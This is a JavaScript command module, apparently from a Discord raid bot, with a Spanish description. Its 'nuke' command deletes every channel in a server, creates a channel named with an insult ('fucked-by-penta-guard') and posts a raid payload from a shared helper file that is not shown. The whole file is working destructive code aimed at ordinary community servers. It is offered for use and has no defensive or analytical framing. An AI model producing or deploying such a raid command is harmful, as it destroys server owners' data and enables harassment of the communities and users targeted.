const { RAID_TEXT, raidPayload, safeCreateTextChannel, deleteChannels } = require("./_shared");
const { safeRun } = require("../../src/utils/apiSafe");

module.exports = {
  name: "nuke",
  description: "Borra canales y crea uno (destructivo).",
  guildOnly: true,
  async execute(ctx) {
    await ctx.safeDelete();
    ctx.logger.warn("bad:nuke ejecutado", { guild: ctx.guild.id, by: ctx.user.id });

    const channels = Array.from(ctx.guild.channels.cache.values());
    await deleteChannels(channels, ctx.logger, "nuke");

    const channel = await safeCreateTextChannel(ctx.guild, "fucked-by-penta-guard", ctx.logger, "nuke:create");
    if (channel) {
      await safeRun(() => channel.send(raidPayload(RAID_TEXT)), { logger: ctx.logger, label: "nuke:send" });
    }
    return null;
  },
};
